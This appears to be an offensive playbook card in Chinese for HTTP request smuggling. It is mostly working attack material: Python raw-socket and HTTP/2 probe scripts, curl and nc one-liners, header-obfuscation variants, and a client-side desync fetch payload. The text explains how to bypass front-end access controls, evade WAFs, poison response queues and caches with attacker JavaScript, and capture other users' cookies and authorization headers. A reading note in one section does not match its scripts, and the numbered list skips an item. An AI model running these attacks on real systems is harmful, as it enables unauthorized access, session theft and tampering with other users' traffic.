---
name: http-smuggling
aliases: ["前后端解析不一致", "某个请求老是卡十秒", "换个方法403变200", "前面挂CDN后面没拦", "长度和编码头一起发"]
description: >-
  前后端协议解析不一致时的工序卡。触发：目标前面挂着 CDN / 反代 / 负载均衡（`Server: cloudflare`、`Via:`、
  `X-Cache`、`X-Served-By`、`openresty`），而访问控制只在最外层生效；`Transfer-Encoding` 与 `Content-Length`
  同发会鬼畜、某个请求莫名慢 5–10 s、前端 403 换个方法变 200、HTTP/2 端点疑似被降级成 HTTP/1.1。
  产出：判定 CL.TE / TE.CL / TE.TE / H2 降级中的哪一类，证据留成原始 TCP 字节，全程不打成 DoS。
group: http
chain_stage: ② 互联网资产权限·协议层
absorbed:
  - http-request-smuggling
  - http-smuggling-advanced
  - http-smuggling-protocol-abuse
  - offensive-request-smuggling
version: 1.0.0
---

# HTTP 请求走私（前后端解析不一致）

## 一、触发信号

- 前端与后端不是同一套栈：`Via:`/`X-Cache`/`X-Served-By`/`CF-Ray`/`X-Varnish`/`Akamai-*` 与 `Server: nginx|openresty` 同现，而应用侧报 `X-Powered-By: PHP`、`Server: Apache-Coyote`。
- `Connection: keep-alive` 且带 `Keep-Alive: timeout=`（连接会复用，走私字节才有附着点）。
- 同一路径 `HEAD` 通但 `GET` 403；`GET` 403 而 `POST` 200（前端 ACL 与后端路由不一致）。
- 响应 `Content-Length` 与 body 实际长度对不上；或发出 `Transfer-Encoding` 后响应头里被抹掉（前端自己吃掉了 TE）。
- 同一连接连发两个请求，第二个回 400/405/501，单发第二个却正常；偶发固定 5–10 s 慢响应（后端在等 body 结束）。

## 二、判据（四档）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `smuggling-confirmed` | 同一 TCP 连接上：注入的唯一标记出现在**第二个响应**的解析结果里——第二请求被拼成非法方法（`GGET`）回 400，或注入路径 `/smg-<RAND>` 落到后端返回 404/200；连续 3 轮复现 ≥2/3 | 类别、原始字节 hexdump、两发响应原文、复现次数 |
| `smuggling-unverified` | 只有时间侧信道：注入半截 chunk 使第二请求延迟 ≥5 s（对照组 <500 ms），三发中两发命中；或稳定 400/505 但读不到自己的标记 | 延迟差值、三发时间戳、响应码序列 |
| `smuggling-hint` | 指纹证明存在双栈解析（前后端 `Server` 不同、TE 被剥离、`TE`+`CL` 同发回 400），但差异没落到「字节被误判位置」上 | 指纹证据 + 哪一发没成 |
| `false-positive` | 异常由客户端自己造的：curl/node 自动合并重复 `CL`、自动加 `Transfer-Encoding: chunked`；400 来自 WAF 拦 TE 头（响应含 `cf-mitigated`、`X-WAF`、WAF 错误页）；前端强制 `Connection: close` 让字节无处附着；H2 前端直接丢弃 TE 头 | 排除原因（必须写明是哪一条） |

**硬门槛**：判定成立要同时满足「同一连接 + 后端视角错位 + 可复现」。只有 400 或只有慢，一律 `unverified`。判定成立后**先跑 §3.0 的限速窗再谈利用**。

## 三、命令

### 3.0 先读：不许打成的形状（红线）

- `Content-Length` 远大于实际 body（挂起 worker 等 body）、`CL: 0` 配大 chunked body 环发——这是连接池耗尽/半开攻击，不是走私。
- 同一路径并发 >1、多线程批量、对 `/login`、`/api/pay`、`/api/order` 一类有状态写接口打；任何配合 `Rapid Reset`、`GOAWAY` 洪泛、大 `SETTINGS` 帧的玩法。
限速窗：单连接最多 2 个请求、两轮之间 `sleep 2`、单发 `timeout 8`、一轮结束立即 `close`；连续 3 次 502/504 立即停 60 s 并记「疑似影响可用性」。标记固定 8 位随机串，不用 `G`/`X`/`0`。

### 3.1 双栈指纹（10 秒判要不要继续）

```bash
export T=<TARGET>; export R=$(openssl rand -hex 4)
curl -sS -D- -o /dev/null --http1.1 "https://$T/?smg=$R" | grep -iE 'server:|via:|x-cache|x-served-by|cf-ray|x-varnish|connection:|keep-alive:|content-length:|transfer-encoding:'
```

### 3.2 CL.TE / TE.CL 原始字节探测（curl 造不出来，必须 socket）

chunk 十六进制长度控制在 2 位（0x10–0xff），`Content-Length: 4` 才成立：

```python
#!/usr/bin/env python3
# smug_probe.py <host> <port> <sni> <clte|tecl> [mark]
import socket, ssl, sys, time
host, port, sni, mode = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
mark = sys.argv[5] if len(sys.argv) > 5 else "CHK"
def send_raw(pkt, wait=8.0):
    s = socket.create_connection((host, port), timeout=wait)
    if port == 443:
        ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=sni)
    s.sendall(pkt); s.settimeout(wait); buf = b""
    try:
        while len(buf) < 262144:
            b = s.recv(65535)
            if not b: break
            buf += b
    except socket.timeout: buf += b"<<TIMEOUT>>"
    s.close(); return buf

H = ("Host: %s\r\nConnection: keep-alive\r\n" % sni).encode()
DET = ("GET /smg-%s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n" % (mark, sni)).encode()
if mode == "clte":     # 前端按 CL=6 收完，后端按 chunked 只看 0 就结束 → 剩下的 G 拼上下一发
    pkt = (b"POST / HTTP/1.1\r\n" + H + b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG") + DET
else:                  # TE.CL：前端按 chunked 收完，后端按 CL=4 只吃 "xx\r\n" → GPOST 成了下一发
    chunk = (b"GPOST / HTTP/1.1\r\nHost: " + sni.encode() + b"\r\n"
             b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n")
    assert 0x10 <= len(chunk) <= 0xff, len(chunk)
    pkt = (b"POST / HTTP/1.1\r\n" + H + b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n"
           + format(len(chunk), "x").encode() + b"\r\n" + chunk + b"\r\n0\r\n\r\n") + DET

t0 = time.time(); out = send_raw(pkt)
open("/tmp/smg-%s-%d.bin" % (mode, int(t0)), "wb").write(out)      # 原始字节必须留
print("[%s] %.2fs %dB responses=%d" % (mode, time.time()-t0, len(out), out.count(b"HTTP/1.")))
print(out[:2000].decode("latin-1"))
```
```bash
python3 smug_probe.py <TARGET_IP> 443 <TARGET_HOST> clte SMG$(openssl rand -hex 3)
python3 smug_probe.py <TARGET_IP> 443 <TARGET_HOST> tecl SMG$(openssl rand -hex 3)
```

读法：无票也 101 → 大概率无鉴权；有票 101、无票 401 → 鉴权正常。`responses=2` 且第二发首行是 `GGET`/`GPOST` 并回 400/405 → `confirmed`；`responses=1` 全是 400 → 看 body 是否 WAF 页，是则 `false-positive`。

### 3.3 TE.TE 混淆矩阵（一端认得出、另一端认不出）

```bash
export T=<TARGET>
for te in 'chunked' 'xchunked' 'chunked, identity' 'identity' '' ' chunked' 'CHUNKED'; do printf '%-18s ' "[$te]"; \
  curl -sS -o /dev/null -w '%{http_code} %{time_total}s\n' --http1.1 -m 8 -H "Content-Length: 6" \
    -H "Transfer-Encoding: $te" -H "Connection: keep-alive" --data-binary $'0\r\n\r\nG' "https://$T/"; sleep 2; done
# 头折叠/行内注入变体（curl 会规范化，用 3.2 的脚本改头部块）
#   Transfer-Encoding : chunked / Transfer-Encoding:\r\n chunked / 两条 TE 头并存
```

### 3.4 H2 降级（h2.CL / h2.TE / h2c 盲转发）

```bash
curl -sS -o /dev/null -w 'h2c:%{http_code} %{size_download}B\n' --http2-prior-knowledge "http://<TARGET>/"
python3 h2csmuggler.py -x "https://<TARGET>" "http://127.0.0.1/admin" --test
```

```python
# h2te.py <host> <path> —— pip install h2；HTTP/2 规范禁 TE，但降级代理常照转
import h2.connection as H2, h2.config as CFG, socket, ssl, sys
host, path = sys.argv[1], sys.argv[2]
s = ssl.create_default_context().wrap_socket(socket.create_connection((host, 443)), server_hostname=host)
c = H2.H2Connection(config=CFG.H2Configuration(client_side=True)); c.initiate_connection()
s.sendall(c.data_to_send()); sid = c.get_next_available_stream_id()
c.send_headers(sid, [(':method', 'POST'), (':scheme', 'https'), (':authority', host), (':path', path),
                     ('content-type', 'application/x-www-form-urlencoded'),
                     ('content-length', '4'), ('transfer-encoding', 'chunked')])
c.send_data(sid, b"0\r\n\r\nSMG", end_stream=True)      # 数据长度与 CL 故意不一致
s.sendall(c.data_to_send()); s.settimeout(8)
try:
    while True:
        d = s.recv(65535)
        if not d: break
        c.receive_data(d); print(c.data_to_send().hex()[:200])
except socket.timeout: print("<<TIMEOUT>>")
```

Burp 侧：Repeater 切 HTTP/2 后**关掉 Inspector 的 `Update Content-Length`**，否则永远测不出。

### 3.5 越权与捕获（confirmed 之后）

前端 ACL 绕过：把 3.2 的 `DET` 换成被前端 403 的 `GET /admin`——前端直连 403、走私后第二发是登录页/后台 JSON 即绕过，这条直接进得分链，权限判定交 `bfla-vertical`。会话捕获：把注入前缀做成「不完整的下一发请求头」，让真实用户请求拼进你的 body；判据是**collector 收到别人的 Cookie/Authorization**，不是收到自己的；带 `SMG<8位>` 标记 + 起止时间，收到即停，不放大。

### 补充：hunt-http-smuggling 的可执行细节

**CL.0 desync（后端干脆忽略 `Content-Length`）——本卡 §3.2 之外的第 4 类**

```bash
# 前端按 CL=6 收 6 字节，后端不认 CL：剩下的 SMUGGL 变成下一发的开头
{ echo -en 'POST / HTTP/1.1\r\nHost: <TARGET>\r\nContent-Length: 6\r\nConnection: keep-alive\r\n\r\nSMUGGL'
  sleep 2
  echo -en 'GET /404 HTTP/1.1\r\nHost: <TARGET>\r\nConnection: close\r\n\r\n'
} | nc -w 10 <TARGET> 443
```

判读：第二发返回的响应里出现 `SMUGGL` 相关错位（或 `/404` 的响应顺序颠倒）= CL.0 成立。这类在后端是 nginx→gunicorn、静态文件处理器、部分 Java 容器时常见。

**H2.CL / H2.TE 是当下主力（用能发 H2 原始帧的工具，别用 curl/裸 socket 打 H2 前端）**

```bash
python3 h2csmuggler.py -x "https://<TARGET>" --h2cl --method GET --path "/" \
  --smuggled-path "/api/internal/admin" --smuggled-host "<TARGET>" --delay 5
python3 h2csmuggler.py -x "https://<TARGET>" --h2te --method POST --path "/" \
  --body "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: <TARGET>\r\n\r\n" --delay 10
python3 h2csmuggler.py -x "https://<TARGET>" --test-all --delay 10
python3 smuggler.py -u "https://<TARGET>/" -m POST --cl-te --timeout 15 -o /tmp/smuggler_results.txt
```

- **AWS ALB 特定**：HTTP/2 listener → HTTP/1.1 target group 时会把 `transfer-encoding` 透传给上游（H2.TE 成立），即使 `server:` 头里看不出 ALB 也要实测。
- Burp 侧记得关 Inspector 的 `Update Content-Length`，H2 里手加 `transfer-encoding: chunked` + body `0\r\n\r\nGET /404 HTTP/1.1\r\n...` 再跟一个真实 `GET /`。

**TE.TE 的四个原始变体（curl 会规范化，用 `$'...'` 或裸 socket 才发得出去）**

```bash
curl -s -X POST "https://<TARGET>/" -H $'Transfer-Encoding:\tchunked' -H 'Content-Length: 4' -d $'0\r\n\r\n' -w '%{http_code}\n'   # tab 注入
curl -s -X POST "https://<TARGET>/" -H 'Transfer-Encoding : chunked' -H 'Content-Length: 4' -d $'0\r\n\r\n' -w '%{http_code}\n'   # 冒号前空格
curl -s -X POST "https://<TARGET>/" -H 'Transfer-Encoding: x' -H 'Transfer-Encoding: chunked' -H 'Content-Length: 4' -d $'0\r\nSMUGGLED\r\n'   # 双头（前取首/后取末）
curl -s -X POST "https://<TARGET>/" -H 'Transfer-Encoding: xchunked' -d $'0\r\n\r\nGET /404 HTTP/1.1\r\nHost: <TARGET>\r\n\r\n'         # 变体拼写
```

**客户端侧 desync（CSD，浏览器自己成为投毒载体）**：受害者的浏览器与代理保持 keep-alive，页面里发一个 `keepalive:true` 的 POST 带悬挂 body 字节，代理把后续同连接请求接到这些字节上。

```html
<script>
fetch('https://<TARGET>/', {method:'POST', mode:'no-cors', keepalive:true,
  headers:{'Content-Type':'application/x-www-form-urlencoded'},
  body:'0\r\n\r\nGET /smuggled HTTP/1.1\r\nHost: <TARGET>\r\nConnection: close\r\n\r\n'});
setTimeout(()=>fetch('/dashboard').then(r=>r.text()).then(t=>console.log(t.slice(0,200))),1000);
</script>
```

前置条件：受害者与目标之间已有活跃连接池；`fetch` 不能设自定义头（靠 `no-cors` + `keepalive`）。用裸 socket 等价验证：`POST` 带 `Content-Length: 30` + `Connection: keep-alive`，紧跟 `GET /dashboard`，看第二条响应是否返回 `/smuggled` 的内容。

**栈适用性（先看指纹再决定投入）**：Envoy ≥1.20 多数路径已加固（CL.TE/TE.CL 常直接 400）；老版本 nginx/HAProxy/Apache 组合、AWS ALB、部分 CDN 降级链仍是高发区。快速判活：`curl -s -X PURGE "https://<TARGET>" -w '%{http_code}'` → 405 = 通、400 = 该层严格。

**HA Rank 四项打分（决定要不要写完整链）**：① `CL+TE` 同发不被 400 拒（+1）；② chunked 探测时间差 >5 s（+2）；③ `TE:\tchunked` 不被拒（+1）；④ H2.CL 报 VULNERABLE（+2）。≥3 才投入写利用。

**判据红线**：错位效果必须落在**别人的请求/会话**上（自己的 follow-up 只是自证解析差异）；`triage` 只认「第二个客户端/受害者拿到我的标记」或「拿到他人 Cookie/Authorization」。

### 补充：offensive-request-smuggling 的可执行细节

**报头字节级混淆矩阵（前端认、后端不认的那些写法）**

```text
Transfer-Encoding : chunked    Transfer-Encoding\t: chunked    Transfer\rEncoding: chunked
Transfer\x00Encoding: chunked  Transfer\x0bEncoding: chunked   Transfer-Encoding: chunked;q=1
Transfer-Encoding: chunked, identity   Transfer-Encoding: identity, chunked
Transfer-Encoding: chunked\x20\x20     Transfer-Encoding: chunked\x0d\x0a
```

**`Content-Length` 多副本（大小写 + 空格全排列，看后端取哪个）**

```text
Content-Length: 10    Content-Length: 20    Content-length: 30
CONTENT-LENGTH: 40    Content-Length : 50
```

判定：把 10/20/30/40/50 分别当「真正的结束位置」构造后续 body，哪种能错位就是后端的取值规则。

**HTTP/2 与 HTTP/3 的重复帧头**：H2 里塞重复伪头与重复 CL（`:method: POST` 之后再 `:method: GET`；`content-length: 0` 之后再来 `content-length: 50`）；HTTP/3 同理（`curl --http3 https://<TARGET>/endpoint`，先看 `curl -I | grep -i alt-svc` 是否有 h3）。降级代理常只保留其中一份。

**h2c 升级走私（明文 HTTP/1.1 前端 + h2c 后端）**

```http
GET / HTTP/1.1
Host: <TARGET>
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__

GET /admin HTTP/1.1
Host: <TARGET>
```

**响应队列投毒（伪造响应给下一个用户）**——走私一段完整伪响应，不必真拿到后端权限：

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Length: 146
Transfer-Encoding: chunked

0

HTTP/1.1 200 OK
Content-Length: 30

<html>Fake Response</html>
```

**慢发送绕检测 + X-Padding 绕 WAF**：请求头分三次发、每次 `sleep 2` 再发走私体（很多规则只在单包完整时命中）；前置 8KB 的 `X-Padding` 让只查前 N 字节的 WAF 漏看后段。

**CONNECT 型走私**（代理允许 CONNECT 时直接打通内网）：`CONNECT internal.service:80 HTTP/1.1` + `Host: <PROXY>`，随后在同连接上发内部请求。

**WebSocket 升级走私**：走私 `GET /socket HTTP/1.1` + `Upgrade: websocket` + `Connection: Upgrade` 建立隧道后，在已建立的 WS 连接里发任意 HTTP（含带 Cookie 的 `GET /admin`）——这是把「协议错位」升级为「长期通道」的常见收口。

**缓存投毒链的完整形态**：走私一个 `/static/innocent.js` 请求，其响应体含攻击者 JS，前端把它缓存到该静态路径上 → 所有引用该 JS 的页面被污染（TTL 内持续）；判据同 `cache-poisoning`：换独立客户端取回并看到 `X-Cache: HIT`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| CL.TE / TE.CL 确认 | 走私 `GET /admin` 绕前端 ACL | `bfla-vertical`、`admin-panel-gate` |
| 能污染下一发请求头 | 会话捕获（他人 Cookie/token） | `session-token-lifecycle` |
| 能指定后端 Host | 经路由打内网 | `host-header-attacks`、`tunnel-c2` |
| 能污染响应队列 | 反射转存储 XSS | `xss-to-admin` |
| 缓存层在中间且键不含 Host | 走私 + 缓存投毒 | `cache-poisoning` |
| 只到 hint（指纹像、判据不过） | 不升级，落一条 hint | `waf-id-baseline` |

## 五、常见假阴性（这几条最容易判成"没有走私"）

1. **拿 curl 测 CL.TE**：curl 合并重复 `Content-Length`、规范化 TE、自动补 CL，双栈差异被抹平。必须 raw socket 或 Burp 关自动 CL。
2. **前端 `Connection: close`**：每请求新连接，走私字节没有下一发可附着，永远测不出。先看响应有没有 `Connection: close`。
3. **HTTPS 直连 IP 但 SNI 填错**：反代按 SNI 选后端，落到默认站点，后端根本不是目标应用。`server_hostname` 必须与 Host 一致。
4. **前端把 TE 整条剥掉 / 标记太常见被吞**：部分 CDN 默认剔除 `Transfer-Encoding`，两边行为其实一致；标记用 `G`/`X`/`0` 会撞上日志采样与 WAF 规则，固定 8 位随机。
6. **把 WAF 的 400 当走私成功 / 只发一发就下结论**：先看响应头有无 `cf-mitigated`、`X-Sec-*`；CL.TE 的错位发生在第二发上，单发永远正常。
7. **HTTP/2 端点用 HTTP/1.1 打**：h2.CL/h2.TE 只在 h2 帧层成立，`--http1.1` 打过去是另一套解析。


## 六、清理与留痕

- 不留长连：每轮结束主动 `close`，`ss -tnp | grep <TARGET_IP>` 确认无残留。
- 原始字节落 `/tmp/smg-<mode>-<ts>.bin`，报告里 `xxd` 贴前 512 字节；**判据靠字节，不靠文字描述**。
- 做过会话捕获的：他人凭据当场销毁（只留 sha256 与长度），报告写明「已删除」；造成过 5xx 要记录时间窗、次数、恢复时间，如实写入。
- 走私是纯内存行为，不落文件、不装组件、不改配置；落库字段：类别 / 目标 / 前后端组件 / 复现次数 / 原始字节路径 / 是否越权成功。

## 七、与相邻卡的分工

- `waf-id-baseline` / `cdn-origin-trace`：指纹与源站测绘归前者两张；源站侧没有 WAF 干扰，判据最干净。
- `bfla-vertical`：走私越过 ACL 之后「这算不算管理权限」由它定，本卡不判权限；`cache-poisoning` 只消费协议错位。

